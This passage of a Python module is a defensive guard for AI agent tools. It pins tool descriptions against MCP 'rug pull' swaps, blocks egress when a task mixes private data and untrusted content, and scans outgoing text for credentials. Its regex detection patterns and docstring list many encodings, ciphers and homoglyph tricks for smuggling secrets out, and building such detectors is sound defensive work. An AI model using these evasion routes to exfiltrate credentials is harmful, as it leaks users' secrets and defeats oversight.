"""txguard core: deterministic transactional containment for agent tools.

Stdlib only. No model calls, no network. Every decision below is a plain
rule evaluated at the tool boundary, so the same call always gets the
same verdict.

Model:
  - Tools are registered once. Registration pins a SHA-256 hash of the
    tool name + description (+ optional schema). If a server later
    presents a different description for the same tool (the MCP
    "rug pull"), calls are blocked until a human re-pins.
  - A task carries taint: has it touched private data? untrusted
    content? If both, egress is blocked (the lethal trifecta).
  - Mutations inside a Transaction snapshot the prior state of every
    file / DB table they touch and capture the after-image of each
    call. rollback() restores prior state and verifies it by hash, but
    never overwrites an item whose current state differs from the
    agent's after-image: a concurrent human edit is preserved and
    reported as a conflict instead of being silently clobbered.
  - Egress payloads are scanned for secret shapes and for concrete
    secret values seen in earlier tool results, under base64, base32,
    base58, base85/ascii85, hex, URL-encoding, quoted-printable,
    byte-value lists (decimal/octal/binary/0x), CSS escapes, reversal,
    separator splitting, case folding, ROT13 and every other
    Caesar shift, Atbash, base45, uuencoding, HTML entities, \\u and
    octal escapes, Unicode lookalikes (fullwidth and
    Cyrillic/Greek homoglyph forms, zero-width and combining-mark
    insertions, invisible tag characters), UTF-16, and compression (gzip/zlib/deflate/bz2/lzma)
    under an encoding, nested up to three layers.
  - preview() renders a dry-run diff of a mutation without applying it.
  - A per-task Budget is a hard kill-switch: calls, estimated tokens,
    and cost. Exceeding any limit blocks the call before it runs.
  - Irreversible tools (send email, charge a card) cannot be undone by
    anyone. txguard gates them instead of pretending otherwise.
"""

from __future__ import annotations

import base64
import binascii
import bz2
import copy
import difflib
import hashlib
import html
import json
import lzma
import os
import quopri
import re
import shlex
import stat
import subprocess
import time
import unicodedata
import zlib
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Callable, Iterable, Optional
from urllib.parse import quote, quote_plus, unquote_plus

from ._canonical import canonical_json
from .git_journal import GitJournal, GitSnapshot
from .journal import (clear_blocking_flags, flags_state,
                      git_control_paths, hash_file,
                      inode_id, link_id, link_mtime_ns, owner_state,
                      read_capped, restore_flags, restore_meta,
                      restore_owner, scan_file, special_type,
                      xattr_state)

# Memory-backend snapshot cap: prior bytes over this are journaled
# as ("oversize", size, sha256) and named not-undoable at rollback
# instead of being loaded whole (a sparse multi-GB file would OOM
# the Guard process and take rollback with it). The git backend
# has no such cap: blobs stream through git plumbing.
MEMORY_SNAPSHOT_MAX_BYTES = 16_000_000


def _file_state(path: Path):
    """Bytes if within the memory cap, else ("oversize", size, hash)."""
    digest, size, data = scan_file(path, MEMORY_SNAPSHOT_MAX_BYTES)
    return data if data is not None else ("oversize", size, digest)

__all__ = [
    "ApprovalRequest",
    "AuditEntry",
    "Blocked",
    "Budget",
    "BudgetExceeded",
    "Guard",
    "MockDB",
    "Policy",
    "RollbackReport",
    "Tool",
    "Transaction",
    "console_approval",
    "pin_hash",
    "scan_secrets",
    "shell_denylist_hits",
]

# ---------------------------------------------------------------- secrets

# Case-insensitive where a lowercased or uppercased copy of the secret is
# still recognisably the same credential shape (akia... is an AWS key id
# with the case folded, and folding case does not make it safe to send).
SECRET_PATTERNS: list[tuple[str, re.Pattern]] = [
    ("aws_access_key", re.compile(r"(?i)\bAKIA[0-9A-Z]{16}\b")),
    ("github_token", re.compile(r"(?i)\bgh[pousr]_[A-Za-z0-9]{20,}\b")),
    ("openai_style_key", re.compile(r"(?i)\bsk-[A-Za-z0-9_-]{16,}\b")),
    ("private_key_block", re.compile(r"(?i)-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----")),
    ("bearer_token", re.compile(r"(?i)\bbearer\s+[A-Za-z0-9._-]{16,}")),
    (
        "env_secret_assignment",
        re.compile(
            r"(?i)\b[A-Z0-9_]*(?:SECRET|TOKEN|PASSWORD|API_KEY|PRIVATE_KEY)"
            r"[A-Z0-9_]*\s*=\s*[^\s\"']{6,}"
        ),
    ),
    ("slack_token", re.compile(r"(?i)\bxox[baprs]-[A-Za-z0-9-]{10,}\b")),
    ("jwt", re.compile(r"(?i)\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{6,}\b")),
]

# Separator-stripped variants: a secret split with spaces, dashes, dots or
# slashes between characters or chunks loses its punctuation, so the
# dash/underscore in the original shape is gone too. These only run on
# separator-stripped text, and the ambiguous prefixes (sk, ghp, bearer)
# additionally require mixed case plus a digit so ordinary long words
# starting with those letters do not trip them.
_DASHLESS_PATTERNS: list[tuple[str, re.Pattern]] = [
    ("aws_access_key", re.compile(r"(?i)akia(?=[0-9a-z]{0,15}\d)[0-9a-z]{16}")),
    (
        "github_token",
        re.compile(r"gh[pousr](?=[A-Za-z0-9]*\d)(?=[A-Za-z0-9]*[A-Z])"
                   r"(?=[A-Za-z0-9]*[a-z])[A-Za-z0-9]{20,}"),
    ),
    (
        "openai_style_key",
        re.compile(r"sk(?=[A-Za-z0-9]*\d)(?=[A-Za-z0-9]*[A-Z])"
                   r"(?=[A-Za-z0-9]*[a-z])[A-Za-z0-9]{24,}"),
    ),
    ("slack_token", re.compile(r"(?i)xox[baprs](?=[A-Za-z0-9]{0,9}\d)[A-Za-z0-9]{10,}")),
    ("private_key_block", re.compile(r"(?i)begin(?:rsa|ec|openssh)?privatekey")),
    (
        "bearer_token",
        re.compile(r"(?i)bearer(?=[A-Za-z0-9]*\d)(?=[A-Za-z0-9]*[A-Z])"
                   r"(?=[A-Za-z0-9]*[a-z])[A-Za-z0-9]{16,}"),
    ),
]

_B64_CANDIDATE = re.compile(r"[A-Za-z0-9+/]{16,}={0,2}|[A-Za-z0-9_-]{16,}={0,2}")
_HEX_CANDIDATE = re.compile(r"[0-9a-fA-F]{32,}")
# Separated hex pairs (od/hexdump space, colon fingerprints, and
# the same pairs joined by dot, underscore, slash, pipe, or
# semicolon) and xxd two-byte groups joined by punctuation.
# Eight pairs (four groups) is the floor, so MAC addresses,
# times, and dates stay out; benign fingerprints decode to
# benign bytes and still need a secret shape to convict.
_HEX_BYTE_RUN = re.compile(
    r"(?<![0-9a-fA-F])(?:[0-9a-fA-F]{2}[\s:,\-._/|;]){7,}"
    r"[0-9a-fA-F]{2}(?![0-9a-fA-F])")
_HEX_GROUP_RUN = re.compile(
    r"\b[0-9a-fA-F]{4}([.:;|/\-_])[0-9a-fA-F]{4}"
    r"(?:\1[0-9a-fA-F]{4}){2,}\b")
# Punctuation-chunked token encodings: whitespace-wrapped base64
# already joins via the whitespace-stripped view, but the same
# chunks joined by a dot, colon, dash, comma, pipe, semicolon,
# underscore, or slash survive every view (the separator is not
# whitespace and not part of the token), so each chunk alone
# decodes to a fragment. Equal-length chunks (last may be
# shorter, padding only there) are the shape; prose, hostnames,
# and paths have varying chunk lengths, and a decoding still
# needs strict printable text plus a secret shape to convict.
# Three patterns because the separator must not be in the chunk
# alphabet: slash is base64, dash/underscore are URL-safe.
_CHUNKED_TOKEN_RUNS = [
    re.compile(r"\b[A-Za-z0-9+/]{4,}([.:,;|\-_])"
               r"[A-Za-z0-9+/]{2,}={0,6}"
               r"(?:\1[A-Za-z0-9+/]{2,}={0,6})*"
               r"(?![A-Za-z0-9+/=])"),
    re.compile(r"\b[A-Za-z0-9+]{4,}(/)"
               r"[A-Za-z0-9+]{2,}={0,6}"
               r"(?:\1[A-Za-z0-9+]{2,}={0,6})*"
               r"(?![A-Za-z0-9+=])"),
    re.compile(r"\b[A-Za-z0-9\-_]{4,}([.:,;|])"
               r"[A-Za-z0-9\-_]{2,}={0,6}"
               r"(?:\1[A-Za-z0-9\-_]{2,}={0,6})*"
               r"(?![A-Za-z0-9\-_=])"),
]
_HEX_ESCAPE_RUN = re.compile(r"(?:\\x[0-9a-fA-F]{2}){8,}")
_OCTAL_ESCAPE_RUN = re.compile(r"(?:\\[0-7]{3}){8,}")
_QP_ESCAPE = re.compile(r"=[0-9A-Fa-f]{2}")
_CSS_ESCAPE_RUN = re.compile(r"(?:\\[0-9a-fA-F]{1,6}[ \t]?){8,}")
_CSS_ESCAPE = re.compile(r"\\([0-9a-fA-F]{1,6})")
# Byte-value lists: decimal codepoints (comma, semicolon, or space
# separated, as in String.fromCharCode(...) or a JSON byte array),
# 0x-prefixed hex bytes, and 8-bit binary groups. The same digit run
# is also read as octal when every token fits, since `163 153 55`
# is an octal byte list, not a decimal one.
_DECIMAL_BYTE_RUN = re.compile(
    r"\b\d{1,3}(?:[ \t]*[,;][ \t]*\d{1,3}|[ \t]+\d{1,3}){7,}\b")
_HEX_PREFIX_BYTE_RUN = re.compile(r"(?:0[xX][0-9a-fA-F]{1,2}[ \t,;]*){8,}")
_BINARY_BYTE_RUN = re.compile(r"(?:\b[01]{8}\b[ \t,;]*){8,}")
_BASE58_CANDIDATE = re.compile(r"[1-9A-HJ-NP-Za-km-z]{20,}")
_BASE58_ALPHABET = (
    "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz")
_B32_CANDIDATE = re.compile(r"[A-Za-z2-7]{16,}={0,6}")
_UNICODE_ESCAPE = re.compile(r"\\u([0-9a-fA-F]{4})|\\U([0-9a-fA-F]{8})")
# ROT13 is only decoded when a ROT13'd secret prefix is present
# (fx- = sk-, nxvn = akia, tuc_ = ghp_, ornere = bearer, ortva = begin,
# kbk = xox, rlw = eyj): decoding every payload would flag benign
# fx- prefixed ids, whose ROT13 is exactly an sk- shape, so the fx-
# hint also requires a key-length mixed-case body (the
# whitespace-stripped form of a benign fx- id otherwise matches).
_ROT13_HINT = re.compile(
    r"\bfx-(?=[A-Za-z0-9_-]*\d)(?=[A-Za-z0-9_-]*[A-Z])(?=[A-Za-z0-9_-]*[a-z])[A-Za-z0-9_-]{24,}\b|(?i:\bnxvn[0-9a-z]{16}\b|\btu[cbhfe]_|"
    r"\bornere\s|-----ortva|\bkbk[oncfe]-|\brlw[a-z0-9_-]{10,}\.)"
)
_ROT13 = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
    "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm",
)
_ATBASH = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
    "ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba",
)
_CAESAR_TABLES = [
    str.maketrans(
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
        "".join(chr((ord(c) - base + shift) % 26 + base)
                for base in (65, 97) for c in
                (chr(base + i) for i in range(26))),
    )
    for shift in range(1, 26)
]
# A Caesar/Atbash candidate is only worth generating when the text
# carries a token shaped like a shifted credential: a short letter
# prefix, a separator, and a long body (or an AKIA/bearer-shaped
# run). Ordinary prose never pays for 26 translations.
_SHIFT_HINT = re.compile(
    r"[A-Za-z]{2,7}[-_][A-Za-z0-9_-]{16,}"
    r"|\b[A-Za-z]{4}[0-9A-Za-z]{16}\b"
    r"|\b[A-Za-z]{6}\s+[A-Za-z0-9._-]{16,}"
    r"|-----\s*[A-Za-z]{5}\s"
)
# Trying all 25 shifts means some benign prefix always lands on a
# secret prefix (fx- is ROT13 for sk-, and every two-letter prefix
# whose letters differ by the right amount shifts to sk- too), so a
# shifted candidate must clear stricter shapes than a plain one:
# key-length bodies with mixed case and a digit, the same gate the
# ROT13 fx- hint uses. A short benign id stays allowed; a real
# shifted key (30+ body chars) still convicts.
_SHIFTED_SECRET_PATTERNS = [
    re.compile(r"(?i)\bAKIA[0-9A-Z]{16}\b"),
    re.compile(r"\bgh[pousr]_(?=[A-Za-z0-9]*\d)(?=[A-Za-z0-9]*[A-Z])"
               r"(?=[A-Za-z0-9]*[a-z])[A-Za-z0-9]{20,}\b"),
    re.compile(r"\bsk-(?=[A-Za-z0-9_-]*\d)(?=[A-Za-z0-9_-]*[A-Z])"
               r"(?=[A-Za-z0-9_-]*[a-z])[A-Za-z0-9_-]{24,}\b"),
    re.compile(r"(?i)-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----"),
    re.compile(r"(?i)\bbearer\s+(?=[A-Za-z0-9._-]*\d)"
               r"(?=[A-Za-z0-9._-]*[A-Z])(?=[A-Za-z0-9._-]*[a-z])"
               r"[A-Za-z0-9._-]{16,}"),
    re.compile(r"\bxox[baprs]-(?=[A-Za-z0-9-]*\d)[A-Za-z0-9-]{10,}\b"),
    re.compile(r"\beyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}"
               r"\.[A-Za-z0-9_-]{6,}\b"),
]
_BASE45_ALPHABET = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ $%*+-./:"
_BASE45_RUN = re.compile(r"[0-9A-Z $%*+\-./:]{20,}")
_UU_LINE = re.compile(r"^[ -`][ -_]{4,}$")
# Latin lookalikes from other scripts: a Cyrillic к in `sк-...` or a
# Greek Α in `ΑKIA...` renders as the credential but matches no ASCII
# pattern, and NFKC does not fold across scripts. Folding these to
# their Latin twins in a scan candidate costs nothing: ordinary
# Russian or Greek prose folds to gibberish with no secret shape.
_HOMOGLYPHS = str.maketrans({
    # Cyrillic
    "\u0410": "A", "\u0412": "B", "\u0421": "C", "\u0415": "E",
    "\u041d": "H", "\u041a": "K", "\u041c": "M", "\u041e": "O",
    "\u0420": "P", "\u0422": "T", "\u0425": "X", "\u0406": "I",
    "\u0408": "J", "\u0405": "S", "\u0430": "a", "\u0432": "B",
    "\u0441": "c", "\u0435": "e", "\u043a": "k", "\u043c": "M",
    "\u043d": "H", "\u043e": "o", "\u0440": "p", "\u0442": "T",
    "\u0445": "x", "\u0443": "y", "\u0456": "i", "\u0458": "j",
    "\u0455": "s", "\u04bb": "h", "\u0501": "d",
    # Greek
    "\u0391": "A", "\u0392": "B", "\u0395": "E", "\u0396": "Z",
    "\u0397": "H", "\u0399": "I", "\u039a": "K", "\u039c": "M",
    "\u039d": "N", "\u039f": "O", "\u03a1": "P", "\u03a4": "T",
    "\u03a7": "X", "\u03b1": "a", "\u03b5": "e", "\u03b9": "i",
    "\u03ba": "k", "\u03bd": "v", "\u03bf": "o", "\u03c1": "p",
    "\u03c4": "t", "\u03c5": "u", "\u03c7": "x", "\u03c9": "w",
    "\u03f2": "c", "\u03f9": "C",
    # Armenian and Latin-extended lookalikes
    "\u0585": "o", "\u0578": "n", "\u057d": "u", "\u0570": "h",
    "\u0251": "a", "\u0261": "g", "\u2113": "l", "\u0131": "i",
    "\u017f": "s", "\u0196": "I", "\u026a": "I", "\u029f": "L",
    "\u0274": "N", "\u1d0f": "O", "\u1d18": "P", "\u0280": "R",
    "\u1d1b": "T", "\u028f": "Y",
    # Dash, slash, and dot variants standing in for ASCII punctuation
    "\u2010": "-", "\u2011": "-", "\u2012": "-", "\u2013": "-",
    "\u2212": "-", "\u2215": "/", "\u2044": "/", "\u2024": ".",
})
# Enclosed Alphanumeric Supplement letters carry no NFKD
# decomposition (unlike circled/squared forms, which fold):
# negative circled, negative squared, and regional indicator
# letters render as their Latin letter but match nothing.
# Ranges are systematic A-Z blocks in the Unicode names.
_HOMOGLYPHS.update({
    base + i: chr(65 + i)
    for base in (0x1F150, 0x1F170, 0x1F1E6) for i in range(26)})
_HOMOGLYPHS.update({0x1F18A: "P", 0x1F1A5: "d"})
# Cherokee and Lisu letters are systematic Latin lookalikes
# (Cherokee Ꭺ renders as A, Lisu ꓮ as A) with no NFKD
# decomposition. Entries are the single-character ASCII
# mappings for those blocks in Unicode's UTS #39
# confusables data, not hand guesses. Ordinary Cherokee
# or Lisu prose folds to gibberish with no secret shape.
_HOMOGLYPHS.update({
    0x13A0: "D", 0x13A1: "R", 0x13A2: "T", 0x13A5: "i",
    0x13A9: "Y", 0x13AA: "A", 0x13AB: "J", 0x13AC: "E",
    0x13AE: "?", 0x13B3: "W", 0x13B7: "M", 0x13BB: "H",
    0x13BD: "Y", 0x13C0: "G", 0x13C2: "h", 0x13C3: "Z",
    0x13CE: "4", 0x13CF: "b", 0x13D2: "R", 0x13D4: "W",
    0x13D5: "S", 0x13D9: "V", 0x13DA: "S", 0x13DE: "L",
    0x13DF: "C", 0x13E2: "P", 0x13E6: "K", 0x13E7: "d",
    0x13EE: "6", 0x13F3: "G", 0x13F4: "B", 0xA4D0: "B",
    0xA4D1: "P", 0xA4D2: "d", 0xA4D3: "D", 0xA4D4: "T",
    0xA4D6: "G", 0xA4D7: "K", 0xA4D9: "J", 0xA4DA: "C",
    0xA4DC: "Z", 0xA4DD: "F", 0xA4DF: "M", 0xA4E0: "N",
    0xA4E1: "L", 0xA4E2: "S", 0xA4E3: "R", 0xA4E6: "V",
    0xA4E7: "H", 0xA4EA: "W", 0xA4EB: "X", 0xA4EC: "Y",
    0xA4EE: "A", 0xA4F0: "E", 0xA4F2: "l", 0xA4F3: "O",
    0xA4F4: "U", 0xA4F8: ".", 0xA4F9: ",", 0xA4FD: ":",
    0xA4FF: "=", 0xAB75: "i", 0xAB81: "r", 0xAB83: "w",
    0xAB93: "z", 0xAB9E: "4", 0xABA4: "w", 0xABA9: "v",
    0xABAA: "s", 0xABAF: "c", 0xABBE: "6",
})
# Every remaining single-character ASCII mapping in
# Unicode's UTS #39 confusables data (v18.0.0) that
# neither NFKD nor the tables above already fold:
# mathematical and enclosed variants, Canadian
# Aboriginal, Vai, Coptic, modifier letters, and
# the long tail of lookalikes across scripts. A
# credential rewritten in these passed the scan whole.
# Generated from confusables.txt, not hand guesses;
# entries that already fold to some ASCII letter
# keep their existing mapping. Ordinary prose in
# these scripts folds to gibberish with no secret shape.
_HOMOGLYPHS.update({
    0x00A1: 'i', 0x00D7: 'x', 0x00FE: 'p', 0x0184: 'b',
    0x018D: 'g', 0x0192: 'f', 0x01A6: 'R', 0x01A7: '2',
    0x01B7: '3', 0x01BC: '5', 0x01BD: 's', 0x01BF: 'p',
    0x01C0: 'l', 0x01C3: '!', 0x021C: '3', 0x0222: '8',
    0x0223: '8', 0x0237: 'j', 0x0241: '?', 0x024C: 'R',
    0x0263: 'y', 0x0269: 'i', 0x026F: 'w', 0x0284: 'f',
    0x028B: 'u', 0x0294: '?', 0x02B9: "'", 0x02BB: "'",
    0x02BC: "'", 0x02BD: "'", 0x02BE: "'", 0x02C2: '<',
    0x02C3: '>', 0x02C4: '^', 0x02C6: '^', 0x02C8: "'",
    0x02CA: "'", 0x02CB: "'", 0x02D0: ':', 0x02D7: '-',
    0x02F4: "'", 0x02F8: ':', 0x037F: 'J', 0x03A5: 'Y',
    0x03B3: 'y', 0x03C3: 'o', 0x03D2: 'Y', 0x03DC: 'F',
    0x03E8: '2', 0x03EC: '6', 0x03ED: 'o', 0x03F3: 'j',
    0x03F8: 'p', 0x03FA: 'M', 0x0417: '3', 0x0423: 'Y',
    0x042C: 'b', 0x0431: '6', 0x0433: 'r', 0x0448: 'w',
    0x0461: 'w', 0x0474: 'V', 0x0475: 'v', 0x04AE: 'Y',
    0x04AF: 'y', 0x04BA: 'h', 0x04BD: 'e', 0x04C0: 'l',
    0x04CF: 'l', 0x04E0: '3', 0x050C: 'G', 0x051A: 'Q',
    0x051B: 'q', 0x051C: 'W', 0x051D: 'w', 0x0545: '3',
    0x054D: 'U', 0x054F: 'S', 0x0555: 'O', 0x055A: "'",
    0x055B: "'", 0x055D: "'", 0x0561: 'w', 0x0563: 'q',
    0x0566: 'q', 0x0575: 'j', 0x057C: 'n', 0x0581: 'g',
    0x0582: 'i', 0x0584: 'f', 0x0586: '$', 0x0589: ':',
    0x05C0: 'l', 0x05C3: ':', 0x05D5: 'l', 0x05D8: 'v',
    0x05D9: "'", 0x05DF: 'l', 0x05E1: 'o', 0x05F3: "'",
    0x060D: ',', 0x0627: 'l', 0x0640: '_', 0x0647: 'o',
    0x0660: '.', 0x0661: 'l', 0x0665: 'o', 0x0667: 'V',
    0x066B: ',', 0x066D: '*', 0x06BE: 'o', 0x06C1: 'o',
    0x06D4: '-', 0x06D5: 'o', 0x06F0: '.', 0x06F1: 'l',
    0x06F5: 'o', 0x06F7: 'V', 0x0701: '.', 0x0702: '.',
    0x0703: ':', 0x0704: ':', 0x07C0: 'O', 0x07CA: 'l',
    0x07CB: 'o', 0x07CC: 'Y', 0x07D3: 'F', 0x07D5: 'b',
    0x07E0: 'T', 0x07F4: "'", 0x07F5: "'", 0x07FA: '_',
    0x0831: ':', 0x0840: 'o', 0x0903: ':', 0x0964: 'l',
    0x0966: 'o', 0x0969: '3', 0x097D: '?', 0x09E6: 'o',
    0x09EA: '8', 0x09ED: '9', 0x0A66: 'o', 0x0A67: '9',
    0x0A6A: '8', 0x0A83: ':', 0x0AE6: 'o', 0x0AE9: '3',
    0x0B03: '8', 0x0B20: 'O', 0x0B66: 'o', 0x0B68: '9',
    0x0BE6: 'o', 0x0C02: 'o', 0x0C66: 'o', 0x0C82: 'o',
    0x0CE6: 'O', 0x0D02: 'o', 0x0D1F: 's', 0x0D20: 'o',
    0x0D66: 'o', 0x0D6D: '9', 0x0D82: 'o', 0x0E50: 'o',
    0x0ED0: 'o', 0x1004: 'c', 0x101D: 'o', 0x1040: 'o',
    0x104A: 'l', 0x105A: 'c', 0x10B9: 'h', 0x10BD: 'S',
    0x10C7: '2', 0x10CD: 'Z', 0x10E7: 'y', 0x10FD: 'S',
    0x10FF: 'o', 0x110B: 'o', 0x11BC: 'o', 0x1200: 'U',
    0x12D0: 'O', 0x1361: ':', 0x1393: ':', 0x1400: '=',
    0x1429: '+', 0x142F: 'V', 0x1433: '>', 0x1438: '<',
    0x144A: "'", 0x144C: 'U', 0x146D: 'P', 0x146F: 'd',
    0x1472: 'b', 0x148D: 'J', 0x14AA: 'L', 0x14BF: '2',
    0x1540: '+', 0x1541: 'x', 0x157C: 'H', 0x157D: 'x',
    0x1587: 'R', 0x15AF: 'b', 0x15B4: 'F', 0x15C5: 'A',
    0x15DE: 'D', 0x15EA: 'D', 0x15F0: 'M', 0x15F7: 'B',
    0x1616: '2', 0x166D: 'X', 0x166E: 'x', 0x1680: ' ',
    0x16B2: '<', 0x16B7: 'X', 0x16C1: 'l', 0x16CC: "'",
    0x16D0: 'l', 0x16D5: 'K', 0x16D6: 'M', 0x16EC: ':',
    0x16ED: '+', 0x1702: '3', 0x172A: '7', 0x1735: '/',
    0x174D: '-', 0x1763: 'x', 0x17E0: 'o', 0x1803: ':',
    0x1809: ':', 0x18D4: '^', 0x1A45: 'o', 0x1A80: 'o',
    0x1A90: 'o', 0x1BEA: 'o', 0x1BEC: 'x', 0x1BF3: '-',
    0x1C82: 'o', 0x1C83: 'c', 0x1C84: '7', 0x1C95: '3',
    0x1CB7: '2', 0x1CBD: 'S', 0x1CBF: 'O', 0x1CF5: 'X',
    0x1D04: 'c', 0x1D11: 'o', 0x1D1C: 'u', 0x1D20: 'v',
    0x1D21: 'w', 0x1D22: 'z', 0x1D26: 'r', 0x1D83: 'g',
    0x1D8C: 'y', 0x1DBA: '^', 0x1E9D: 'f', 0x1EFF: 'y',
    0x2018: "'", 0x2019: "'", 0x201A: ',', 0x201B: "'",
    0x2028: ' ', 0x2029: ' ', 0x2032: "'", 0x2035: "'",
    0x2039: '<', 0x203A: '>', 0x2041: '/', 0x2043: '-',
    0x204E: '*', 0x2053: '~', 0x205A: ':', 0x212E: 'e',
    0x213D: 'y', 0x21BF: 'l', 0x2216: '\\', 0x2217: '*',
    0x2223: 'l', 0x2228: 'v', 0x222A: 'U', 0x2236: ':',
    0x223C: '~', 0x22A4: 'T', 0x22C1: 'v', 0x22C3: 'U',
    0x22FF: 'E', 0x2373: 'i', 0x2374: 'p', 0x237A: 'a',
    0x23FD: 'l', 0x2502: 'l', 0x2503: 'l', 0x2571: '/',
    0x2572: '\\', 0x2573: 'X', 0x2768: '(', 0x2769: ')',
    0x276E: '<', 0x276F: '>', 0x2772: '(', 0x2773: ')',
    0x2774: '{', 0x2775: '}', 0x2795: '+', 0x2796: '-',
    0x27CB: '/', 0x27CD: '\\', 0x27D9: 'T', 0x2800: ' ',
    0x292B: 'x', 0x292C: 'x', 0x29E2: 'w', 0x29F5: '\\',
    0x29F8: '/', 0x29F9: '\\', 0x2A2F: 'x', 0x2C6B: 'Z',
    0x2C6C: 'z', 0x2C82: 'B', 0x2C85: 'r', 0x2C8C: 'Z',
    0x2C8D: 'z', 0x2C8E: 'H', 0x2C92: 'l', 0x2C93: 'i',
    0x2C94: 'K', 0x2C98: 'M', 0x2C9A: 'N', 0x2C9C: '3',
    0x2C9E: 'O', 0x2C9F: 'o', 0x2CA2: 'P', 0x2CA3: 'p',
    0x2CA4: 'C', 0x2CA5: 'c', 0x2CA6: 'T', 0x2CA8: 'Y',
    0x2CA9: 'y', 0x2CAC: 'X', 0x2CBA: '-', 0x2CBB: '-',
    0x2CBD: 'w', 0x2CC4: '3', 0x2CC6: '/', 0x2CC7: '/',
    0x2CCA: '9', 0x2CCB: '9', 0x2CCC: '3', 0x2CCE: 'P',
    0x2CCF: 'p', 0x2CD0: 'L', 0x2CD2: '6', 0x2CD3: '6',
    0x2CDC: '6', 0x2CFF: "'", 0x2D2D: 'z', 0x2D38: 'V',
    0x2D39: 'E', 0x2D4A: 'l', 0x2D4F: 'l', 0x2D51: '!',
    0x2D54: 'O', 0x2D55: 'Q', 0x2D5D: 'X', 0x2D66: '<',
    0x2E12: ',', 0x2E40: '=', 0x2E62: '(', 0x2E63: ')',
    0x2F02: '\\', 0x2F03: '/', 0x3007: 'O', 0x3014: '(',
    0x3015: ')', 0x301C: '~', 0x3033: '/', 0x30A0: '=',
    0x30CE: '/', 0x3112: 'T', 0x311A: 'Y', 0x3147: 'o',
    0x31D2: '/', 0x31D3: '/', 0x31D4: '\\', 0x4E05: 'T',
    0x4E2B: 'Y', 0x4E36: '\\', 0x4E3F: '/', 0xA50B: 'T',
    0xA543: '6', 0xA557: 'B', 0xA56F: 'l', 0xA576: 'S',
    0xA589: '8', 0xA5CB: 'E', 0xA60C: '=', 0xA60E: '.',
    0xA644: '2', 0xA647: 'i', 0xA6C9: 'Z', 0xA6DF: 'V',
    0xA6EB: '?', 0xA6EF: '2', 0xA731: 's', 0xA75A: '2',
    0xA76A: '3', 0xA76E: '9', 0xA76F: '9', 0xA778: '&',
    0xA781: 'l', 0xA789: ':', 0xA78A: '=', 0xA78B: "'",
    0xA78C: "'", 0xA798: 'F', 0xA799: 'f', 0xA79F: 'u',
    0xA7AB: '3', 0xA7AE: 'l', 0xA7B2: 'J', 0xA7B3: 'X',
    0xA7B4: 'B', 0xA7FA: 'w', 0xA7FE: 'l', 0xA830: 'l',
    0xA8CE: 'l', 0xAA5D: 'l', 0xAA7D: '-', 0xAB32: 'e',
    0xAB35: 'f', 0xAB3D: 'o', 0xAB47: 'r', 0xAB48: 'r',
    0xAB4E: 'u', 0xAB52: 'u', 0xAB5A: 'y', 0xAB64: 'a',
    0xABEC: '.', 0xFBA6: 'o', 0xFBA7: 'o', 0xFBA8: 'o',
    0xFBA9: 'o', 0xFBAA: 'o', 0xFBAB: 'o', 0xFBAC: 'o',
    0xFBAD: 'o', 0xFD3E: '(', 0xFD3F: ')', 0xFE30: ':',
    0xFE31: 'l', 0xFE3F: '^', 0xFE58: '-', 0xFE5D: '(',
    0xFE5E: ')', 0xFE8D: 'l', 0xFE8E: 'l', 0xFEE9: 'o',
    0xFEEA: 'o', 0xFEEB: 'o', 0xFEEC: 'o', 0xFF89: '/',
    0xFFB7: 'o', 0xFFE8: 'l', 0x10140: ')', 0x10141: '(',
    0x1015B: ':', 0x1017E: 'f', 0x1018B: 'd', 0x10190: '=',
    0x10191: '-', 0x10282: 'B', 0x10286: 'E', 0x10287: 'F',
    0x1028A: 'l', 0x10290: 'X', 0x10292: 'O', 0x10295: 'P',
    0x10296: 'S', 0x10297: 'T', 0x1029B: '+', 0x102A0: 'A',
    0x102A1: 'B', 0x102A2: 'C', 0x102A5: 'F', 0x102AB: 'O',
    0x102B0: 'M', 0x102B1: 'T', 0x102B2: 'Y', 0x102B4: 'X',
    0x102CF: 'H', 0x102F5: 'Z', 0x10301: 'B', 0x10302: 'C',
    0x10309: 'l', 0x1030F: 'O', 0x10311: 'M', 0x10315: 'T',
    0x10317: 'X', 0x1031A: '8', 0x1031C: 'b', 0x1031F: '*',
    0x10320: 'l', 0x10322: 'X', 0x1032D: '<', 0x10404: 'O',
    0x10415: 'C', 0x1041B: 'L', 0x10420: 'S', 0x1042C: 'o',
    0x1043D: 'c', 0x10448: 's', 0x104B4: 'R', 0x104C2: 'O',
    0x104CE: 'U', 0x104D2: '7', 0x104EA: 'o', 0x104F6: 'u',
    0x10507: 'Z', 0x1050E: 'l', 0x10513: 'N', 0x10516: 'O',
    0x10518: 'K', 0x1051B: 'C', 0x1051D: 'V', 0x10525: 'F',
    0x10526: 'L', 0x10527: 'X', 0x10926: 'l', 0x1092C: 'o',
    0x10A50: '.', 0x10AF5: ':', 0x10C13: 'X', 0x10C17: 'O',
    0x10C1F: 'V', 0x10C20: 'Y', 0x10C21: 'M', 0x10C3E: 'l',
    0x10C82: 'X', 0x10CA5: 'l', 0x10CC2: 'x', 0x10CFA: 'l',
    0x10CFC: 'X', 0x10D07: 'o', 0x11002: ':', 0x11047: 'l',
    0x11053: '=', 0x11055: '+', 0x11082: ':', 0x110C0: 'l',
    0x11124: 'o', 0x11141: 'l', 0x11182: ':', 0x111C5: 'l',
    0x1123A: ':', 0x11302: 'o', 0x113D4: 'l', 0x11445: '8',
    0x1144B: 'l', 0x114D0: 'o', 0x115BE: ':', 0x115C5: 'l',
    0x11641: 'l', 0x116AC: ':', 0x11706: 'v', 0x1170A: 'w',
    0x1170E: 'w', 0x1170F: 'w', 0x11838: ':', 0x118A0: 'V',
